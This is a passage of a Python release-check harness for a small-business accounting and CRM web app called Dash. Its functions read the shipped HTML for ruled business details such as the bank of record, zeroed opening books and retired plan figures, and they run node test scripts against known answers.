    yes("label: 'Dash Books — system of record'", 'the accounting path no longer names Dash Books as the system of record')
    no('unpaid advisory relationship', 'Dash Learn still calls mentorship unpaid', learn)
    no('draws: st.draws + 4000', 'the floor draw moves a counter again'); no('13 Nov 12:26', 'the floor draw writes its typed audit line again')
    for t in ('in breach on the live book', 'concentration 100% in one client', 'the cash floor is in breach', 'set-but-untested'): no(t, 'the capital map states a finding it does not read: ' + t)
    for t in ('Greedy when others are fearful', 'Earn while you sleep'): no(t, 'a rule title reads as a saying: ' + t)
    no("if (Component.BOOKMODE === 'customer' && !lines.some(", 'an empty journal entry is refused in customer books only')
    yes("if (!lines.some(l => String(l.account || '').trim() && (num(l.debit) || num(l.credit)))) {", 'the empty journal entry refusal is gone')
    yes("this.setState(st => (st && st.locked) ? null : this._i463Merge(st));", 'a brand-new book no longer takes the catalog families at first load')
    yes("x.name === 'Sweep' && x.status === 'completed' && x.concl !== 'cancelled'", 'a cancelled sweep is counted as a result somewhere', 7); no("x.status === 'completed')", 'a sweep read counts cancelled runs')
    yes("At most one failed sweep open at a time, each restored within 24 hours", 'the Delivery target is not the one ruled', 2); yes("Dash opened on four business days a week, with Today and Books each used weekly", 'the Use target is not the one ruled')
    print('rulings: %d rulings of 1 and 2 Dec read in the shipped files, all as ruled' % 9 if not bad else '; '.join(bad))
    return bad

def banking(root):
    """Item 542: DashRite has no business bank account until Wise issues one, and its address carries no suite. Read in the shipped files:
    the payroll set-up names no Wells Fargo checking or routing number and keeps the AMEX Business ••1005 company card; every page prints the firm address with 2608, as on Sunbiz; and the
    history of what the owner paid personally (Visa debit ••2826, AMEX ••2002) stays on the books."""
    import glob as _g
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; bad = []
    seed = src[src.find('payroll: {'):src.find('payroll: {') + 700]
    for t in ("Wells Fargo", "4417", "063107513"):
        if t in seed: bad.append('banking: the payroll set-up names %s again' % t)
    if "cardIssuer: 'American Express',\n      cardAccount: 'AMEX Business \u2022\u20221005'," not in seed: bad.append('banking: the company card AMEX \u2022\u20221005 is missing from the payroll set-up')
    if "cardAccount: 'AMEX Business \\u2022\\u20221005' };" in src: bad.append('banking: the load step clears the company card again')
    if "acct: 'Wells Fargo" in src: bad.append('banking: the owner draw names a Wells Fargo account again')
    if 'Wells Fargo Business Checking' in src: bad.append('banking: the bank set-up names Wells Fargo Business Checking again')
    if "['bank', 'Open the business bank account', 'Wise Business" not in src: bad.append('banking: the bank set-up row no longer plans Wise')
    if "bankName: 'Wise Business'," not in seed or "if (pr && Component.BOOKMODE !== 'customer' && !done.wise1) {" not in src: bad.append('banking: Wise is not the bank of record in the payroll set-up')   # Item 543
    terms = [m.group(0) for m in re.finditer(r"(?:Accepted payment|Payment by|Balance by|ACH, credit card)[^'\"\n]{0,160}Zelle[^'\"\n]{0,40}", src)]
    if len(terms) < 7 or re.search(r'[Vv]enmo', src): bad.append('banking: Venmo is named again, after the Chair dropped it on 4 Dec (%d terms lines read)' % len(terms))
    if 'v.qlGroups = [' not in src or "name: 'Banking and payments'" not in src or "href: 'https://search.google.com/search-console" not in src: bad.append('banking: Quick links are not grouped, or the analytics links are missing')
    pages = [src] + [open(f, encoding='utf-8', errors='replace').read() for f in sorted(_g.glob(os.path.join(root, '*.html')))]
    if any(re.search(r'1314 E\.? Las Olas (Blvd|Boulevard)(?!,? (Suite )?2608)', t) for t in pages): bad.append('banking: a page prints the firm address without 2608')   # Item 599: the firm's own address; a gathering venue elsewhere on Las Olas is not the firm address
    if "L.push('1314 E Las Olas Blvd, 2608, Fort Lauderdale, FL 33301');" not in src: bad.append('banking: the letter address no longer carries 2608')   # 6 Dec alignment: the letter writes the address as ruled on 4 Dec, the Sunbiz form
    if src.count('Wells Fargo Visa debit \\u2022\\u20222826') < 13 or src.count('AMEX \u2022\u20222002') < 18: bad.append('banking: the owner-paid history on the books has changed')
    print('banking: no business bank named before Wise, the AMEX \u2022\u20221005 company card kept, the address carries 2608 as on Sunbiz, owner-paid history kept' if not bad else '; '.join(bad))
    return bad

def books0(root):
    """Item 544: Dash Books open at zero on 1 December 2026 and go live on 1 January 2027. Read in the shipped files: the seed carries no invoice and no
    revenue, the real setup expenses and the entries that post them stay, the seed trial balance ties with income, cash and receivables at zero, 3000 Owner
    equity is derived by the reset step rather than typed, the CRM seed is what it was at 9b8df14, and new AMEX receipts are captured to the AMEX Business ••1005."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; bad = []
    a0 = src.rfind('\n', 0, src.find('contacts: ['))
    def arr(key):
        i = src.find('\n    ' + key + ': [', a0)
        if i < 0: return None
        i = src.find('[', i); d = 0; q = None; p = i
        while p < len(src):
            c = src[p]
            if q:
                if c == '\\': p += 2; continue
                if c == q: q = None
            elif c in '\'"`': q = c
            elif c in '[{(': d += 1
            elif c in ']})':
                d -= 1
                if d == 0: return src[i:p + 1]
            p += 1
    def rows(a):
        d = 0; q = None; n = 0; p = 0
        while a and p < len(a):
            c = a[p]
            if q:
                if c == '\\': p += 2; continue
                if c == q: q = None
            elif c in '\'"`': q = c
            elif c in '[{(':
                d += 1
                if d == 2 and c in '{[': n += 1
            elif c in ']})': d -= 1
            p += 1
        return n
    inv = arr('invoices')
    if inv is None or rows(inv): bad.append('books0: the seed carries %d invoice(s); the book opens at zero on 1 December 2026' % rows(inv or ''))
    ex = arr('expenses')
    if rows(ex) != 30: bad.append('books0: the seed holds %d expense rows, wanted the 30 real setup expenses' % rows(ex))
    for k in range(1, 9):
        if src.count("id: 'je-%d'" % k) != 1: bad.append('books0: journal entry je-%d is missing from the seed' % k)
    coa = arr('coa') or ''
    bal = {m.group(1): float(m.group(2)) for m in re.finditer(r"code: '(\d{4})'[^}]*?balance: (-?[\d.]+)", coa)}
    tb = round(sum(bal.values()), 2)
    nz = sorted(c for c, v in bal.items() if (c.startswith('4') or c in ('1000', '1100')) and abs(v) > 0.005)
    if abs(tb) > 0.005 or nz: bad.append('books0: the seed trial balance reads %.2f with %s non-zero; wanted a tie with income, cash and receivables at zero' % (tb, ', '.join(nz) or 'nothing'))
    if '2220' not in bal: bad.append('books0: the AMEX Business ••1005 card payable (2220) is missing from the chart')
    if src.count("coa = coa.map(a => (a && a.code === '3000') ? Object.assign({}, a, { balance: Math.round(-others * 100) / 100 }) : a);") != 1: bad.append('books0: 3000 Owner equity is no longer derived as the tying figure in the reset step')
    if "this.setState(st => (st && st.locked) ? null : this._reset544(st));" not in src or "if (Component.BOOKMODE === 'customer') return null;" not in src[src.find('_reset544(st) {'):src.find('_reset544(st) {') + 1200]: bad.append('books0: the reset step no longer runs on load, or runs in a customer book')
    crm = {k: rows(arr(k)) for k in ('contacts', 'neighborhood', 'deals', 'hotlist', 'partners', 'activities', 'lost', 'estimates', 'bdPipeline', 'bdSent')}
    want = {'contacts': 1, 'neighborhood': 1, 'deals': 0, 'hotlist': 10, 'partners': 5, 'activities': 6, 'lost': 5, 'estimates': 5, 'bdPipeline': 1, 'bdSent': 0}   # read from the seed at 9b8df14, before the reset
    moved = ['%s %d (was %d)' % (k, crm[k], want[k]) for k in want if crm[k] != want[k]]
    if moved: bad.append('books0: the CRM seed moved: ' + ', '.join(moved))
    if "const v_paid = /amex|american express|card/.test(v_body) ? 'AMEX Business \\u2022\\u20221005'" not in src: bad.append('books0: a new AMEX receipt is no longer captured to the AMEX Business ••1005')
    print('books0: the seed opens at zero (no invoice, income, cash and receivables at 0, trial balance %.2f), 30 real expenses and je-1 to je-8 kept, 3000 derived by the reset step, CRM seed as at 9b8df14, AMEX receipts to ••1005' % tb if not bad else '; '.join(bad))
    return bad

def _call_args(text, i):
    """i is the index of an opening parenthesis. Returns the call's top-level arguments as written, with strings and nesting honoured."""
    depth = 0; q = None; p = i; args = []; a0 = i + 1
    while p < len(text):
        ch = text[p]
        if q:
            if ch == '\\': p += 2; continue
            if ch == q: q = None
        elif ch in '\'"`': q = ch
        elif ch in '([{': depth += 1
        elif ch in ')]}':
            depth -= 1
            if depth == 0:
                last = text[a0:p].strip()
                if last or args: args.append(last)
                return args
        elif ch == ',' and depth == 1: args.append(text[a0:p].strip()); a0 = p + 1
        p += 1
    raise ValueError('a call does not close')

def typedrows(root):
    """Item 451: a status is worked out from the book, or it reads Blind and names what it lacks. It is never typed.
    Each line below names one place the survey of 2 December 2026 found typed statuses: the helper that draws the row, which of its
    arguments is the status, and the typed values that are a fault there. Every row in the place is read, and a place that holds
    fewer rows than its floor (about four in five of the rows read that day: 13, 22, 25, 35, 9, 30 and 15) is itself a fault, so the
    step cannot pass by reading nothing."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; bad = []; rows = 0
    word = ("'Strong'", "'Watch'", "'Act'"); mark = ('true', 'false')
    places = [   # name, where it starts, where it ends, helper, status argument, typed values that are a fault, fewest rows
        ('rate card', "      ratecard: (() => {", "      ratios: (() => {", 'R', -1, word, 10),
        ('financial ratios', "      ratios: (() => {", "{ kicker: 'Reading the panel', value: 'Strong · Watch · Act'", 'R', -1, word, 18),
        ('key indicator tiles', "const OK = 'var(--state-ok)', WATCH = 'var(--state-warn)', BAD = 'var(--state-bad)', NA = 'var(--color-neutral-500)';", "exportScreen: () => this.exportScreenXlsx(", 't', 4, ('OK', 'WATCH', 'BAD'), 20),
        ('KPI library', "const fin4 = [K('Revenue growth rate',", "const all = fin4.concat(cli4, ski4, peo4);", 'K', 3, ("'On track'", "'Watch'", "'Act'"), 28),
        ('capital moves', "const mv = (n, name, rag, read) => ({ kicker: 'Move ' + n", "_covenantVM(s, glCash) {", 'mv', 2, ("'green'", "'amber'", "'red'"), 9),
        ('report cards', "const monthGrades = [", "const defs = {", 'grade', 3, mark, 24),
        ('review figures', "title: 'Quarterly review — Q3 2026',", "g('Exit run rate into CY2027'", 'g', 2, mark, 12),
    ]
    for name, a, b, fn, pos, typed, least in places:
        if src.count(a) != 1: bad.append('typedrows: the %s could not be found to read' % name); continue
        i = src.index(a); j = src.find(b, i + len(a))
        if j < 0: bad.append('typedrows: the %s has no end to read to' % name); continue
        seg = src[i:j]; n = 0
        for m in re.finditer(r"(?<![\w$.])%s\(\s*(?:\d+\s*,\s*)?'" % re.escape(fn), seg):
            try: args = _call_args(seg, seg.index('(', m.start()))
            except ValueError: bad.append('typedrows: a %s row could not be read' % name); continue
            n += 1; k = pos if pos < 0 else (pos if len(args) > pos else None)
            if k is not None and args[k] in typed:
                lab = [x for x in args[:2] if x.startswith("'")]; bad.append('typedrows: %s · %s carries the typed status %s' % (name, (lab[0].strip("'") if lab else '?'), args[k]))
        rows += n
        if n < least: bad.append('typedrows: the %s holds %d rows, under its floor of %d' % (name, n, least))
    lit = re.findall(r"rag\('(?:green|amber|red)'\)", src)
    if lit: bad.append('typedrows: %d status colour(s) are typed in a call, such as %s' % (len(lit), lit[0]))
    if src.count("color: rag(tied ? 'green' : 'red')") != 1: bad.append('typedrows: the Super lens trial balance no longer takes its colour from the tie')
    print('typedrows: %d rows read in %d places, none carries a typed status' % (rows, len(places)) if not bad else '; '.join(bad))
    return bad

def retired(root):
    """Item 451 Pass 2: a plan figure the Chair has retired stays off every screen. The $500,000 CY2027 year was retired on 30 November 2026
    and the $175,000 ninety-day target on 2 December 2026, with the daily and monthly figures worked from them. The app's own account of
    past passes may name them, and so may the rule that retires a saved book's old target and one dated line of the decision log. Those
    are set aside by name before the read, and each must still be there, so the step cannot pass on a file it did not recognise."""
    sys.path.insert(0, root); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]; bad = []
    t0 = src.find('\n  _cmdxTrace('); m = re.compile(r'\n  [A-Za-z_$][\w$]*\([^)]*\) \{').search(src, t0 + 10) if t0 >= 0 else None
    if t0 < 0 or not m: bad.append('retired: the build trace could not be found to set aside'); body = src
    else: body = src[:t0] + src[m.start():]
    for keep in ('"legacy": {"target": "500000"', 'Retired the saved $500,000 CY2027 target; the year now reads the four quarters (Item 518)', 'This book still carried the retired $500,000 CY2027 target.', 'Founder pay builds to $175,000 within 90 days instead.'):
        if body.count(keep) != 1: bad.append('retired: a line allowed to name a retired figure is missing or repeated: ' + keep[:48])
        body = body.replace(keep, '')
    pat = re.compile(r'\$500,000|\$500K|(?<![\d.="])500000(?!\d)|\$175,000|\$175[kK]|(?<![\d.])175000(?!\d)|\$1,916|(?<![\d.])1916(?!\d)|\$14,583|(?<![\d.])14583(?!\d)')
    hits = [x for x in pat.finditer(body) if not (x.group(0) == '500000' and body[x.start() - 2:x.start()] == ', ' and body[x.end():x.end() + 1] == ',')]   # a bare 500000 between two commas is a drawing offset in the slide export, not a figure
    bad += ['retired: the retired figure %s stands in the app near: %s' % (x.group(0), body[max(0, x.start() - 40):x.start() + 30].replace('\n', ' ')) for x in hits[:6]]
    for f in ('app-command.html', 'db-practice.html', 'db-cfo-forecast-accuracy.html'):
        t = open(os.path.join(root, f), encoding='utf-8').read()
        if re.search(r'\$500,000|\$500K|(?<![\d.])500000(?!\d)', t): bad.append('retired: %s still shows the retired CY2027 figure' % f)
    if 'Retired on 30 November 2026.' not in open(os.path.join(root, 'db-cy2027-plan.html'), encoding='utf-8').read(): bad.append('retired: db-cy2027-plan.html shows the old plan with no retirement notice')
    # 5 Dec 2026, on the Chair's word: two brand lines are retired everywhere. "One meaningful victory at a time" is gone, and "The dash
    # starts here" is now "The Dash Starts Now!". The words may be split by markup, so the read allows tags and spaces between them.
    # The one place allowed to name a retired line is the rule that strips it from a saved Strategy chain; it is set aside by name.
    G = r'(?:\s|&nbsp;|\u00a0|<[^>]{0,200}>)+'; LINE = re.compile('one' + G + 'meaningful' + G + 'victory|dash' + G + 'starts' + G + 'here', re.I)
    SCRUB = "/ One meaningful victory at a time\\.?/i.test(e.text)) ? Object.assign({}, e, { text: e.text.replace(/ One meaningful victory at a time\\.?/i, '') }) : e) /* retired line, 5 Dec 2026 */"
    if body.count(SCRUB) != 1: bad.append('retired: the rule that strips the retired line from a saved chain is missing or repeated')
    for x in list(LINE.finditer(body.replace(SCRUB, '')))[:3]: bad.append('retired: the retired line "%s" stands in the app near: %s' % (re.sub(r'<[^>]*>|\s+', ' ', x.group(0))[:40], body.replace(SCRUB, '')[max(0, x.start() - 40):x.start()].replace('\n', ' ')))
    for f in sorted(os.listdir(root)):
        if f.endswith(('.html', '.js')) and f != 'index.html':
            t = open(os.path.join(root, f), encoding='utf-8', errors='replace').read(); x = LINE.search(t)
            if x: bad.append('retired: the retired line "%s" stands in %s' % (re.sub(r'<[^>]*>|\s+', ' ', x.group(0))[:40], f))
    print('retired: no retired plan figure or retired line stands in the app or its pages, and the old plan page carries its notice' if not bad else '; '.join(bad))
    return bad

def grounds(root, base, out):
    """Item 501: the ground view on BD command reads a fixture of HOT Leads pages to its known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'grounds.js'), base + 'index.html', out + '/grounds.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'grounds: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['grounds: no output'])[-1]] if r.returncode else []   # Item 512: whole line kept; a 600-character cut hid the last fault from the control check on slow runners

def brainmap(root, base, out):
    """Item 515: the Live Brain Map reads its known answers: colour rules, pulses, motion, accessibility, phone width and every node's screen."""
    r = subprocess.run(['node', os.path.join(HERE, 'brainmap.js'), base + 'index.html', out + '/brainmap.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'brainmap: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['brainmap: no output'])[-1]] if r.returncode else []

def finset(root, base, out):
    """Item 518 Pass 1: Finance Settings reads its known answers: the ruled plan on a fresh book, the year derived from the quarters, the retired target not read."""
    r = subprocess.run(['node', os.path.join(HERE, 'finset.js'), base + 'index.html', out + '/finset.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'finset: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['finset: no output'])[-1][:600]] if r.returncode else []

def perf(root, base, out):
    """Item 523: Dash Performance by known answer. Coverage and colours are worked out here, outside the app, from capability-register.json and the
    shipped files; perf.js must read the same, meet the GitHub, speed, use and outcome known answers, and its Excel export must open."""
    reg = json.load(open(os.path.join(root, 'capability-register.json'), encoding='utf-8')); files = {}
    def rd(f):
        if f not in files:
            q = os.path.join(root, f); files[f] = open(q, encoding='utf-8').read() if os.path.exists(q) else None
        return files[f]
    col = {'green': 0, 'amber': 0, 'grey': 0, 'red': 0}; found = part = 0
    for c in reg['cells']:
        if c['status'] in ('server', 'none'): col['grey'] += 1; continue   # Item 600: none = not built, no claim
        page = rd('app-%s.html' % c['s']); f = rd(c['probe']['file'])
        loads = page is not None and (c['probe']['file'] == 'app-%s.html' % c['s'] or c['probe']['file'] in page)
        if not (loads and f is not None and c['probe']['needle'] in f): col['red'] += 1
        elif c['status'] == 'partial': col['amber'] += 1; part += 1
        else: col['green'] += 1; found += 1
    cov = int((found + part / 2) / len(reg['cells']) * 1000 + 0.5) / 10
    exp = os.path.join(out, 'perf-expected.json'); json.dump({'cov': cov, 'colours': col, 'cells': len(reg['cells'])}, open(exp, 'w'))
    r = subprocess.run(['node', os.path.join(HERE, 'perf.js'), base + 'index.html', exp, out + '/perf.json', root], capture_output=True, text=True)
    line = (r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'perf: no output'])[-1]; print(line[:700])
    faults = [line[:900]] if r.returncode else []
    try: x = json.load(open(out + '/perf.json')).get('export')
    except Exception: x = None
    if x: faults += ['perf: Excel export will not open: %s %s' % e for e in opens([x])]
    elif not r.returncode: faults.append('perf: Excel export was not saved')
    return faults

def living(root, base, out):
    """Item 522: the Living Brain reads its known answers: the council ring from the app ballot on both screens, ambient motion apart from data, the home card matching the map."""
    r = subprocess.run(['node', os.path.join(HERE, 'living.js'), base + 'index.html', out + '/living.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'living: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['living: no output'])[-1][:900]] if r.returncode else []

def rendermem(root, base, out):
    """Item 525: the render memory never outlives its render. The app's own rule 21 test must read Satisfied on a changed copy of the book."""
    r = subprocess.run(['node', os.path.join(HERE, 'rendermem.js'), base + 'index.html', out + '/rendermem.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'rendermem: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['rendermem: no output'])[-1][:600]] if r.returncode else []

def firstload(root):
    """Item 525 Pass 2: the first open never lays out the raw markup of every screen. Known answers: the template head hides <x-dc> before
    the runtime reads it, and the loader swaps the asset ids in one pass over the template, not one pass per id."""
    sys.path.insert(0, root); from codec import decode
    pre, src, post = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read()); faults = []
    head = src[:src.find('</head>')]
    if 'x-dc{display:none!important}' not in head: faults.append('firstload: the raw markup of every screen is no longer hidden on first open, so the browser lays it all out before Dash starts')
    if '.split(uuid).join(' in pre: faults.append('firstload: the loader swaps asset ids one full pass per id again')
    print(('; '.join(faults) if faults else 'firstload: ' + 'raw screen markup hidden from the first frame; asset ids swapped in one pass'))
    return faults

def numfmt(root, base, out):
    """Item 525 Pass 3: remembered number formats print exactly what the browser's own formatter prints, case for case."""
    r = subprocess.run(['node', os.path.join(HERE, 'numfmt.js'), base + 'index.html', out + '/numfmt.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'numfmt: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['numfmt: no output'])[-1][:600]] if r.returncode else []

def books(root, base, out):
    """Item 527 Batch 1: Dash Books by known answer. Two books kept apart, the same Books screens in both, a planted OFX and CSV through the
    Reconcile tab, a bank rule adding one line, the cash flow statement tying to the ledger, and a clean customer trial balance."""
    r = subprocess.run(['node', os.path.join(HERE, 'books.js'), base + 'index.html', out + '/books.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'books: no output'])[-1][:900])
    return [(r.stdout.strip().splitlines() or ['books: no output'])[-1][:1200]] if r.returncode else []

def decide(root, base, out):
    """Item 530 Passes 2 and 4: Today opens with one result, one number and three actions; no decision without a first action. By known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'decide.js'), base + 'index.html', out + '/decide.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'decide: no output'])[-1][:600])
    return [(r.stdout.strip().splitlines() or ['decide: no output'])[-1][:600]] if r.returncode else []

def crm(root, base, out):
    """Item 539 Passes 3, 4 and 6, by known answer. Pass 3: no control reads only Open, Go or View, in the template or on a screen that carries
    a named route, and no named route is blank. Pass 4: every HOT Leads row carries a lead score that agrees with its parts; a rule only
    proposes until Approve is pressed; a High ticket in the Client Portal is due by the next day. Pass 6: the Company performance targets
    read Finance settings."""
    import re
    sys.path.insert(0, ROOT); from codec import decode
    src = decode(open(os.path.join(root, 'index.html'), encoding='utf-8').read())[1]
    tpl = src[:src.find('<script type="text/x-dc"')]
    vague = [tpl[max(0, m.start() - 80):m.start()].split('<')[-1][:70] for m in re.finditer(r'>\s*(?:<i[^>]*></i>\s*)?(?:Open|Go|View)\s*(?:<i[^>]*></i>\s*)?</(?:button|a)>', tpl)]
    bad = ['crm: a control reads only Open, Go or View in the template (<%s ...)' % vague[0]] if vague else []
    print('crm: %d control(s) in the template read only Open, Go or View' % len(vague))
    r = subprocess.run(['node', os.path.join(HERE, 'crm.js'), base + 'index.html', os.path.join(root, 'sweep', 'crm-label-screens.json'), out + '/crm.json'], capture_output=True, text=True)
    print((r.stdout.strip().splitlines() or [r.stderr.strip()[-200:] or 'crm: no output'])[-1][:900])
    return bad + ([(r.stdout.strip().splitlines() or ['crm: no output'])[-1][:900]] if r.returncode else [])

def ask(root, base, out):
    """Item 549, retired in Item 593: "Ask this page" lived in the launcher kit, which the six products on dash-product.js replace."""
    print('ask: retired with the launcher kit (Item 593)')
    return []

def talent(root, base, out):
    """Item 550 Passes 1 and 2: critical roles and regrettable-loss segments, by known answer through the screens' own writers: the risk count,
    a role with no named successor read as Empty, a ready successor counted toward the bench, exposure that respects a backup, the early-exit
    rate, a risk cleared on its own line, and both screens held at 390 px."""
    r = subprocess.run(['node', os.path.join(HERE, 'talent.js'), base + 'index.html', out + '/talent.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('talent:')] or ['talent: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def erp552(root, base, out):
    """Item 552: the final ERP build, by known answer through Dash's own writers. Sales to cash converts EST-1044 through proposal, contract,
    engagement and invoice, each naming its source; a credit above the open balance is refused and a $500 credit lowers the invoice to $1,000
    with a reversing entry; the Pipeline board reads face and weighted per column and writes every move to the deal's history; three POs read
    1 matched and 2 mismatched, flagged on Today and Payables; bulk status, export and move act on the ticked lines only; Ctrl+K finds records;
    the client timeline lists the invoice and the credit; the touched screens hold at 390 px."""
    r = subprocess.run(['node', os.path.join(HERE, 'erp552.js'), base + 'index.html', out + '/erp552.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('erp552:')] or ['erp552: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def i553(root, base, out):
    """Item 553: world-class ERP, by known answer through Dash's own writers. Pass 2 (data honesty): the dashboard reads the plan of record,
    never the retired $68,250 year or $4,500 month; an unpaid invoice leaves Blended DSO Blind, never -Infinity; Sales analytics reads Blind
    and No target set, never NaN; the Job projector reads the plan of record; a deal saved with a stage outside the board is flagged and
    never blanks the app; the retired Won stamp is gone."""
    r = subprocess.run(['node', os.path.join(HERE, 'i553.js'), base + 'index.html', out + '/i553.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i553:')] or ['i553: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def ar553(root, base, out):
    """Item 553 Pass 11 (the Chair, 6 Dec 2026): accrual basis and the December close, by known answer through Dash's own writers. Send
    invoice posts Dr 1100 / Cr 4000 at once and Record payment clears 1100; a saved book's open invoices post once on load (a deposit to 2200,
    a part-paid invoice its open balance) and the client's final invoice moves the deposit to 4000; the PDF software charge reads Owner-paid
    and the owner-paid tie holds; the compliance accrual counts month-ends from 1 December 2026 and close task 7 says what is owed."""
    r = subprocess.run(['node', os.path.join(HERE, 'ar553.js'), base + 'index.html', out + '/ar553.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('ar553:')] or ['ar553: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def bella40(root, base, out):
    """Item 553 Pass 5: Bella's 40-question bank on a seeded firm book, pass mark 40 of 40: 20 book answers with their known figure and a
    source, 3 labelled calculations, 10 declines with no figure, and 7 requests to act that leave the book unchanged."""
    r = subprocess.run(['node', os.path.join(HERE, 'bella40.js'), base + 'index.html', out + '/bella40.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('bella40:')] or ['bella40: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[:-1] or lines] if r.returncode else []

def board559(root, base, out):
    """Item 559: the Board of Advisors by known answer through the app's own rule: 8 seats at 92.0, veto line 46.5, council 630.0, Chair 15.0,
    total 737.0; veto out, veto in, both ties on the Chief Advisor, a Blind board and one short of the line each meet their answer; a legal
    dissent reaches the Chair; the live ballot carries the three-step path and the Founders card shows the same Board line."""
    r = subprocess.run(['node', os.path.join(HERE, 'board559.js'), base + 'index.html', out + '/board559.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('board:')] or ['board: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines[1:] or lines] if r.returncode else []

def i652(root, base, out):
    """Item 652: approved Dash Fractionals overflow is paid with the month's days and the statement closes by the 3rd; a new firm book opens on
    the rule, a book saved on the older rule follows once, and a customer book is never touched."""
    r = subprocess.run(['node', os.path.join(HERE, 'i652.js'), base, out + '/i652.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i652:')] or ['i652: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i651(root, base, out):
    """Item 651: every 2027 Dash Mentorship gathering keeps its month and its date reads to be determined, Fort Lauderdale virtual in January;
    Next gathering counts the month; a saved book's nexus notes follow once, only as seeded, and a customer book is never touched."""
    r = subprocess.run(['node', os.path.join(HERE, 'i651.js'), base, out + '/i651.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i651:')] or ['i651: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []

def i650(root, base, out):
    """Item 650: the Dash Raptor standalone's sample price list carries the seven Dash Fractionals seats at their client day rates, the
    DashRite-only card stays out of the sample, and the list holds at 390 px."""
    r = subprocess.run(['node', os.path.join(HERE, 'i650.js'), base, out + '/i650.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i650:')] or ['i650: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i660(root, base, out):
    """Item 660: the project charts, the operations ladder, seats by company size, the leader tools and the session topics by known answer."""
    r = subprocess.run(['node', os.path.join(HERE, 'i660.js'), base, out + '/i660.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i660:')] or ['i660: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i663(root, base, out):
    """Item 663: People & HR by known answer: the six in-house registers, the twelve deliverables, the template forms, the HR risk check, ready-made
    project steps, hours to an invoice, the starter classes, the yearly people dates, the new session topics and the portal request list."""
    r = subprocess.run(['node', os.path.join(HERE, 'i663.js'), base, out + '/i663.json'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith('i663:')] or ['i663: no output ' + r.stderr.strip()[-300:]]
    print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i664(root, base, out):
    """Item 664: Dash Learning and Development and Dash Mentorship stand alone: every screen in every role, who reads what, the refusals, a course
    graded, a match taken to its certificate, a deletion, a signed-in run on a fake Dash Core, and no price on the Mentorship page."""
    r = subprocess.run(['node', os.path.join(HERE, 'i664.js'), base + '/'], capture_output=True, text=True)
    lines = [l for l in r.stdout.splitlines() if l.startswith(('i664:', 'FAULT'))] or ['i664: no output ' + r.stderr.strip()[-300:]]
    lines = [l.replace('FAULT ', 'i664: ') for l in lines]; print('\n'.join(l[:600] for l in lines))
    return [l[:600] for l in lines] if r.returncode else []


def i667(root, base, out):
    """Item 667: folders, playbook and Update in every app, and what waits crossing between them, the main Dash Raptor, Brain and Second Seat."""
    r = subprocess.run(['node', os.path.join(HERE, 'i667.js'), base + '/'], capture_output=True, text=True)
